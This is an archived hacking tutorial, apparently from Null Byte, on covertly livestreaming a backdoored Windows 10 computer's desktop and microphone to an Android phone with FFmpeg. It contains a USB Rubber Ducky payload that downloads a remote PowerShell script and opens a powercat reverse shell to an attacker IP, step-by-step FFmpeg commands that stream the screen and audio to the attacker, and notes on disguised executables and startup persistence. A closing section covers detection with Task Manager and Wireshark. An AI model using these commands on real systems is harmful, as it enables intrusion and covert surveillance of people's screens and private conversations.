---
title: "Backdoor Windows 10 & Livestream the Desktop (Without RDP)"
description: "The Windows 10 desktop and microphone can be livestreamed without using Remote Desktop Protocol (RDP) software and without opening any ports on the target..."
pubDate: 2019-05-06
updatedDate: 2019-05-07
cover: ./cover.webp
tags: ["Archive", "Null Byte", "Initial Access", "Execution", "Collection", "Command & Control", "Backdoor", "Android", "Windows"]
---

> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/android-for-hackers-backdoor-windows-10-livestream-desktop-without-rdp-0193190/) before 2022 and is reproduced here for archival purposes.

The Windows 10 desktop and microphone can be livestreamed without using Remote Desktop Protocol (RDP) software and without opening any ports on the target computer. A hacker with low user privileges can monitor and exfiltrate a target's every move and private conversation in real time no matter where they are. Hackers are watching and listening, and there are few ways to protect yourself.

## Understanding the FFmpeg Attack

FFmpeg is a multimedia framework able to encode, stream, and play most file formats on Windows, macOS, and Unix-based distributions. It's a portable and standalone software, meaning it can run as a single executable without any installation or configuration.

The hacker downloads FFmpeg software on both the attacker's system and the target Windows 10 computer. They create a listener on the Android attack system that will intercept the incoming video stream from the Windows 10 computer. The video stream is saved to a local file and played using the Android device.

Below is an example livestream created using a compromised Windows 10 desktop and intercepted with an Android phone. The frame rate is a bit low, which was done intentionally to [minimize the CPU load on the target machine](https://null-byte.wonderhowto.com/how-to/hacking-macos-secretly-livestream-someones-macbook-screen-remotely-0185013/#jump-step5) as well as create a smaller video file (AVI) on the Android.

![](/img/archive/android-for-hackers-backdoor-windows-10-livestream-desktop-without-rdp/01.gif)

Much like how [macOS can be covertly hacked to livestream the entire desktop](https://null-byte.wonderhowto.com/how-to/hacking-macos-secretly-livestream-someones-macbook-screen-remotely-0185013/), Windows 10 is equally vulnerable to such attacks. Even at a low frame rate, an attacker can monitor a target's every move in real time.

These attacks can be carried out quickly without administrative privileges by merely downloading the FFmpeg executable and running a single command. All without the target's knowledge or being caught by antivirus software.

## Backdoor the Target Windows 10 Computer

This article assumes a remote backdoor ([Netcat](https://null-byte.wonderhowto.com/how-to/hack-like-pro-use-netcat-swiss-army-knife-hacking-tools-0148657/)) has been established already. Taking control of a Windows 10 device can be accomplished in several ways, including:

### USB Rubber Ducky

The [USB Rubber Ducky](https://null-byte.wonderhowto.com/collection/usb-rubber-ducky/) is a popular keystroke injection tool. As shown in my other guide on [using an Android phone and USB Rubber Ducky to backdoor Windows 10](https://null-byte.wonderhowto.com/how-to/android-for-hackers-backdoor-windows-10-using-android-phone-usb-rubber-ducky-0192608/), the [below Ducky payload](https://null-byte.wonderhowto.com/how-to/android-for-hackers-backdoor-windows-10-using-android-phone-usb-rubber-ducky-0192608/#jump-step5) is capable of establishing a root shell in just a few seconds via PowerShell.


```powershell
DELAY 5500
GUI r
DELAY 700
STRING powershell /w 1 /C $a=$env:TEMP;Set-ExecutionPolicy Bypass;wget https://cutt.ly/cW13i -o $a\d.ps1;ipmo $a\d.ps1;powercat -c 192.168.0.208 -p 1234 -e powershell
CTRL-SHIFT ENTER
DELAY 850
ALT y
```

### Bypass the Login Password

Similarly, where physical access is possible, a Windows 10 computer can be backdoored by dropping a malicious file in the [StartUp directory](https://null-byte.wonderhowto.com/how-to/hacking-windows-10-break-into-somebodys-computer-without-password-exploiting-system-0183743/#jump-step5).

Windows maintains "Startup" folders to launch programs at boot automatically. This was designed for convenience and allows users to place legitimate application shortcuts (e.g., web browsers, word processors, media players) and scripts into the StartUp folder at any time. StartUp folders are commonly abused by attacker's to establish some degree of persistence to the device.

In my guide on [breaking into a Windows 10 computer without a Password](https://null-byte.wonderhowto.com/how-to/hacking-windows-10-break-into-somebodys-computer-without-password-setting-up-payload-0183584/), a simple Msfvenom payload is used to control the Windows 10 device remotely. But realistically, a more advanced [undetectable payload](https://null-byte.wonderhowto.com/how-to/hacking-windows-10-create-undetectable-payload-part-1-bypassing-antivirus-software-0185055/) or sophisticated PowerShell payload would be used to maintain persistence.


### USB Dead Drop

USB dead drops are a useful technique for compromising computers. This topic is covered in-depth in my guide on [hacking WPA2 Wi-Fi Passwords with USB dead drops)](https://null-byte.wonderhowto.com/how-to/hack-wpa2-wi-fi-passwords-using-jedi-mind-tricks-usb-dead-drops-0185290/). The featured payload is designed for exfiltrating Wi-Fi passwords but can be substituted with other PowerShell payloads capable of interacting with Netcat listeners.


### Email Attachment with an Undetectable Payload

In my guide on [creating an undetectable payload](https://null-byte.wonderhowto.com/how-to/hacking-windows-10-create-undetectable-payload-part-1-bypassing-antivirus-software-0185055/), executables are disguised to appear as ordinary PDF and TXT files. This makes emailing malicious attachments possible. Below is a GIF of an executable disguised as a text file.


![](/img/archive/android-for-hackers-backdoor-windows-10-livestream-desktop-without-rdp/02.gif)

Make no mistake, the file on the right is an executable. When the fake text file is clicked, it opens a new document using Notepad, the default text editor in Windows 10. After opening Notepad, it silently executes an embedded PowerShell payload which creates a backdoor into the Windows 10 computer.

### Capture & Decrypt the Login Password

If a Wi-Fi network is shared with the target Windows 10 computer, it may be possible to intercept [NTLM hashes](https://en.wikipedia.org/wiki/NTLM#NTLMv2) (shown below, in red).

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./03.webp)

NTLM credentials are based on data obtained during the interactive logon process and consist of a domain name, a username, and a [one-way hash](https://msdn.microsoft.com/en-us/library/ms721586(v=vs.85).aspx#_security_hash_gly) of the user's password. NTLM uses an encrypted protocol to authenticate a user without sending the user's password in plaintext over the network.

Unfortunately, the [HMAC-MD5](https://en.wikipedia.org/wiki/HMAC) hashing algorithm used by NTLM is still highly susceptible to brute-forcing attacks, allowing tens of millions of password attempts per minute â even when the attack is performed using older Android phones and [Raspberry Pis](https://null-byte.wonderhowto.com/collection/raspberry-pi/).

In my guide on [intercepting and decrypting Windows passwords](https://null-byte.wonderhowto.com/how-to/hacking-windows-10-intercept-decrypt-windows-passwords-local-network-0184536/), the attack is covered in greater detail. After brute-forcing the target's login password, it would be possible to log in and quickly embed a backdoor using **[schtasks](https://null-byte.wonderhowto.com/how-to/android-for-hackers-backdoor-windows-10-using-android-phone-usb-rubber-ducky-0192608/#jump-step9)** or the StartUp folder.


### Social Engineering (Other Tactics)

There's no telling how many different ways a target can be tricked into opening a file containing a stager or payload. Inconspicuous or otherwise unremarkable items like a birthday card or post-it note can be used to entice and disarm unsuspecting targets. Common, everyday items can set complex social engineering hacks into motion as shown in my guide on [hacking Wi-Fi passwords with a birthday card](https://null-byte.wonderhowto.com/how-to/hack-anyones-wi-fi-password-using-birthday-card-part-1-creating-payload-0183043/).


![Greeting card with a birthday message for mom, featuring cartoon dogs and a small memory card.](./04.webp)

Again, the payload featured in this article can be substituted with a different, more complex PowerShell script. It's the social engineering and human-hacking aspect that should be taken into consideration.

## Set Up the UserLAnd App on Android

UserLAnd is an Android app that makes it possible to install Linux distributions alongside the Android OS. This is accomplished completely without rooting or wiping the Android device. Lightweight Kali or Debian operating systems can be up and running in minutes with just a few clicks.

A Kali OS is required to follow along, check out Distortion's guide on [turning an Android phone into a hacking device without root](https://null-byte.wonderhowto.com/how-to/android-for-hackers-turn-android-phone-into-hacking-device-without-root-0189649/), as well as my guide on [hacking WPA2 Wi-Fi passwords using Android](https://null-byte.wonderhowto.com/how-to/android-for-hackers-exfiltrate-wpa2-wi-fi-passwords-using-android-powershell-0192242/). They both cover the UserLAnd basics and setting up Kali Linux, Ngrok, and essential software you'll need.

Once you install and configure everything, connect to the OS [via SSH with ConnectBot](https://null-byte.wonderhowto.com/how-to/android-for-hackers-turn-android-phone-into-hacking-device-without-root-0189649/#jump-step4) (or JuiceSSH or the built-in SSH client).

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./05.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./06.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./07.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./08.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./09.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./10.webp)

## Install FFmpeg in Kali on Android

First, FFmpeg needs to be installed on the attacker's device, to properly intercept the livestream coming from the hacked Windows 10 computer. Install FFmpeg in Kali (UserLAnd) using the below command.

```bash
sudo apt-get update && sudo apt-get install ffmpeg
```

## Start the FFmpeg Listener from Android

To receive incoming streams, use the below command to start FFmpeg.

```
screen ffmpeg -i udp://0.0.0.0:10001 /sdcard/Download/livestream.avi
```

Screen is prepended to the command, making it possible to close the UserLAnd SSH session without terminating the running FFmpeg command. Readers are encouraged to [learn to use Screen](https://null-byte.wonderhowto.com/how-to/hacking-windows-10-break-into-somebodys-computer-without-password-setting-up-payload-0183584/#jump-step4) as it makes it easy to transition between shells.

This FFmpeg command will open UDP port (**udp://**) 10001 and accept input (**-i**) streams on every available interface (**0.0.0.0**). It will then save the stream to the /sdcard/Download/ directory in AVI format with the file name "**livestream.avi**." The port number and file name can be changed if needed but always use the /sdcard/Download/ directory to make the file available to the Android OS and VLC app.

To detach from the Screen session without stopping the FFmpeg listener, press _Ctrl-a_, then _d_.

## Download FFmpeg on the Backdoored Windows 10 Computer

All of the following commands in steps 5, 6, and 7 are done via the backdoored Windows 10 device. These steps assume a [Netcat shell has been established](https://null-byte.wonderhowto.com/how-to/android-for-hackers-backdoor-windows-10-livestream-desktop-without-rdp-0193190/#jump-step1).

Execute the below [Invoke-Webrequest](https://docs.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-6) (**iwr**) command to download the FFmpeg ZIP onto the Windows 10 computer. At the time of this writing, the last version is v20190506-fec4212. To make sure you have the latest version, use the Android web browser, head over to [ffmpeg.zeranoe.com/builds/](https://ffmpeg.zeranoe.com/builds/), and copy the latest version's URL from there.

```powershell
iwr -Uri 'https://ffmpeg.zeranoe.com/builds/win64/static/ffmpeg-20190506-fec4212-win64-static.zip' -Outfile $env:TEMP\ffmpeg.zip
```

Invoke-Webrequest will download (**-Uri**) the FFmpeg ZIP and save it (**-Outfile**) to the temp directory (**$env:TEMP**) with the file name **ffmpeg.zip**.

## Unzip the Archive

PowerShell versions >5.1 have a handy decompression function called **[Expand-Archive](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.archive/expand-archive?view=powershell-5.1)**. Expand-Archive can be used to unzip the ffmpeg.zip in the target's temp directory quickly.

```powershell
Expand-Archive -Path $env:TEMP\ffmpeg.zip -DestinationPath $env:TEMP\ffmpeg\
```

Expand-Archive will take the input file (**$env:TEMP\ffmpeg.zip**) and unzip it into (**-DestinationPath**) a new folder called **ffmpeg\**.

When that's done, change (**cd**) into the new ffmpeg\ directory. Use the wildcard (*) path name as shown below to autocomplete the version number in the directory name.

```powershell
cd "$env:TEMP\ffmpeg\ffmpeg*\bin\"
```

Then, list the files in the directory to ensure the **ffmpeg.exe** is available.

```
ls
```

```
Directory: C:\Users\IEUser\AppData\Local\Temp\ffmpeg\ffmpeg-20190116-51978ae-win64-static\bin

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        1/16/2019   4:14 AM       64969728 ffmpeg.exe
-a----        1/16/2019   4:14 AM       64856064 ffplay.exe
-a----        1/16/2019   4:14 AM       64877568 ffprobe.exe
```

As we can see, the executable is available. It's now possible to start livestreaming the target's entire desktop.

## Livestream the Windows 10 Desktop

FFmpeg supports several useful output formats. It can stream the entire desktop with or without audio through the target's microphone. Below will cover streaming video-only, audio-only, as well as video and audio simultaneously.

### Video Streaming Only

To start streaming _only_ the target's entire desktop without sound, use the below **ffmpeg.exe** command via the Netcat backdoor.

```
.\ffmpeg.exe -f gdigrab -i desktop -f dshow -f avi udp://192.168.0.208:10001
```

The [Graphics Device Interface](https://en.wikipedia.org/wiki/Graphics_Device_Interface) (**-f gdigrab**) and [DirectShow](https://docs.microsoft.com/en-us/windows/desktop/directshow/directshow) (**-f dshow**) Windows components are responsible for representing graphics and transmitting them to connected monitors and printers. FFmpeg essentially taps into these components (**-i desktop**) and sends the output (**udp://**) to the attacker's server in AVI (**-f avi**) format.

When using the above command, remember to change the attacker's IP address (**192.168.0.208**) to the IP used by the Android device hosting the FFmpeg listener. As the computer is livestreaming, the video will be available in Android's Downloads app (or the "Downloads" folder in Files, My Files, or a similarly named app).

For more on GDI and DirectShow and the available command arguments, check out FFmpeg's documentation on "[gdigrab](https://ffmpeg.org/ffmpeg-devices.html#gdigrab)," "[desktop](https://trac.ffmpeg.org/wiki/Capture/Desktop)," and "[dshow](https://ffmpeg.org/ffmpeg-devices.html#dshow)."

### Audio Streaming Only

It may be more desirable in some scenarios to only stream audio overheard by the computers built-in microphone. In that case, first, list the available input interfaces built-in to the Windows 10 computer.

```
.\ffmpeg.exe -list_devices true -f dshow -i dummy

ffmpeg version N-92981-g51978aefe8 Copyright (c) 2000-2019 the FFmpeg developers
  built with gcc 8.2.1 (GCC) 20181201

[dshow @ 0000021d3560a480] DirectShow audio devices
[dshow @ 0000021d3560a480]  "Microphone (Realtek High Definition Audio)"
[dshow @ 0000021d3560a480]     Alternative name "@device_cm_{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}\wave_{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}"
```

Notice the "Microphone (Realtek High Definition Audio)" interface in my FFmpeg output. It may appear differently based on the kind of hardware and microphone used by the backdoored Windows 10 computer.

Copy and input the audio interface name exactly as it appears into the following command, with double-quotes.

```
.\ffmpeg.exe -f dshow -i audio="Microphone (Realtek High Definition Audio)" -f avi udp://192.168.0.208:10001
```

The **-i** argument instructs FFmpeg to use the **audio=** input when streaming to the attacker's server.

### Video & Audio Streaming Simultaneously

To stream the entire desktop while recording audio at the same time, use the below command.

```
.\ffmpeg.exe -f dshow -i audio="Microphone (Realtek High Definition Audio)":video="desktop" -f avi udp://192.168.0.208:10001
```

Similar to the **audio=** argument, here, both the **video=** and **audio=** inputs are being used when streaming to the attacker's server. The input devices are separated by a colon (**:**) and must always use double-quotes.

## Watch & Listen to the Stream in Real Time

The built-in Android video player isn't able to play the streaming video/audio while the file is actively being created (streaming). There are other noteworthy video players that may be able to play video files this way, but only VLC was tested for this article. Feel free to substitute it with a different, equally adequate video player. VLC is available via the F-Droid repository and Google Play Store.

- **F-Droid Link: [VLC for Android](https://f-droid.org/en/packages/org.videolan.vlc)**
- **Play Store Link: [VLC for Android](https://play.google.com/store/apps/details?id=org.videolan.vlc)**

After installing VLC, navigate to the Android's Downloads app (or the "Downloads" folder in Files, My Files, or a similarly named app) to find the "livestream.avi" file. Notice how the file size continues to increase as the file streams the Windows 10 desktop.

To open the file in VLC, highlight the AVI, select either the more options icon plus "Open With" or the share button, then hit "VLC" or "Play with VLC." VLC will continue to play the file as long as the FFmpeg connection is established.

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./11.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./12.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./13.webp)

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./14.webp)

## How to Protect Yourself from FFmpeg Attacks

It's unlikely that antivirus software will defend against these types of attacks on Windows 10. After all, FFmpeg isn't considered a malicious application, and it doesn't attempt to open ports or modify sensitive files on the computer.

### Search for Possibly Malicious Apps

If you've never heard of FFmpeg and are certain it hasn't been installed by another application, then FFmpeg probably has no business on the computer. A simple search will help locate related files on the computer.

First, open the File Explorer and click on "This PC" in the far-left column. This step is important. Otherwise, it will only search the current directory. Then, search for "ffmpeg" in the top-right corner.

![File directory view showing various files and folders on a computer.](./15.webp)

Notice the FFmpeg EXE and ZIP in the Temp\ directory. At this point, it's probably best to disconnect the computer from the internet and router and begin forensic investigations to identify by whom and when the device was compromised.

### Use Task Manager to Spot Data-Stealing Apps

If the computer is actively livestreaming the data, the Windows 10 Task Manager can be used to view running background processes, applications, and services. It can also be used to analyze system resources, for example, identifying applications taking up too much RAM or CPU.

To open the Task Manager, search for "Task Manager" and open it as an administrator by right-clicking it. The task manager needs to be started with admin privileges to view anything running by a root backdoor.

![Task Manager menu in Windows search interface.](./16.webp)

Notice the "ffmpeg.exe" using 30% of the of the CPU. A patient attacker may [optimize the FFmpeg command](https://null-byte.wonderhowto.com/how-to/hacking-macos-secretly-livestream-someones-macbook-screen-remotely-0185013/#jump-step5) to minimize its overall load on the CPU, so it may not always be detectable this way.

![Task Manager displaying processes and resource usage on a Windows computer.](./17.webp)

![CPU usage and performance metrics displayed in Task Manager.](./18.webp)

![Task Manager displaying processes and resource usage on a Windows computer.](./19.webp)

![CPU usage and performance metrics displayed in Task Manager.](./20.webp)

To stop FFmpeg, right-click on the process, and select the "End Task" option. Again, it's probably best to immediately disconnect the computer from the internet and router at this point.

### Use Wireshark to Spot Data-Stealing Apps

Keep in mind, a clever attacker may rename the ffmpeg.exe to something less obvious like "explorer.exe" or "Service Host." For a more comprehensive look at data leaving the Windows 10 computer, download and install [the latest version](https://www.wireshark.org/) of [Wireshark](https://null-byte.wonderhowto.com/collection/wireshark/). During the installation process, be sure to install WinPcap as it's a required dependency of Wireshark.

![Network setup interface showing installation progress and settings for capturing network data.](./21.webp)

Open Wireshark and start capturing on all available interfaces. If an attacker is actively livestreaming the desktop, a large amount of data will be seen leaving the network.

![Data analysis software displaying a table of numerical records and metrics.](./22.webp)

It might be difficult to identify a large amount of data leaving the computer as malicious. Windows 10 does a number of things in the background that might be misinterpreted as _shady_. Analyzing the individual packets won't help much either. If this is an FFmpeg attack, it can be identified (with certainty) using the below method.

First, right-click on one of the UDP packets, and select "Follow," then "UDP Stream."

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./23.webp)

A new Wireshark window will pop up. Take note of the "[client pkts](https://img.wonderhowto.com/img/51/42/63684490208051/0/android-for-hackers-backdoor-windows-10-livestream-desktop-without-rdp.w1456.jpg)" in the bottom-left corner. This number will continue to increase as Wireshark compiles the UDP packets into a single stream. Be patient here. If the attacker has been livestreaming for a prolonged period of time, this process can take Wireshark several minutes to complete.

When Wireshark is done, the "Show and save data as" option will become available. Change it to "Raw" and wait for Wireshark to finish compiling again.

![Android for Hackers: How to Backdoor Windows 10 & Livestream the Desktop (Without RDP)](./24.webp)

Finally, click the "Save as" button and save the data with the "ive_been_hacked.avi" file name. The video will then be playable by the Windows 10 video player. When playing the AVI, if it's clearly a video of the entire desktop or audio recordings of your private conversations, then your computer has been hacked. Disconnect it from the router immediately.

That's all there is to executing and detecting FFmpeg attacks. Follow me on Twitter [@tokyoneon_](https://x.com/tokyoneon_) and let me know if you have any questions or concerns there or below in the comments here.



> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/android-for-hackers-backdoor-windows-10-livestream-desktop-without-rdp-0193190/) before 2022 and is reproduced here for archival purposes.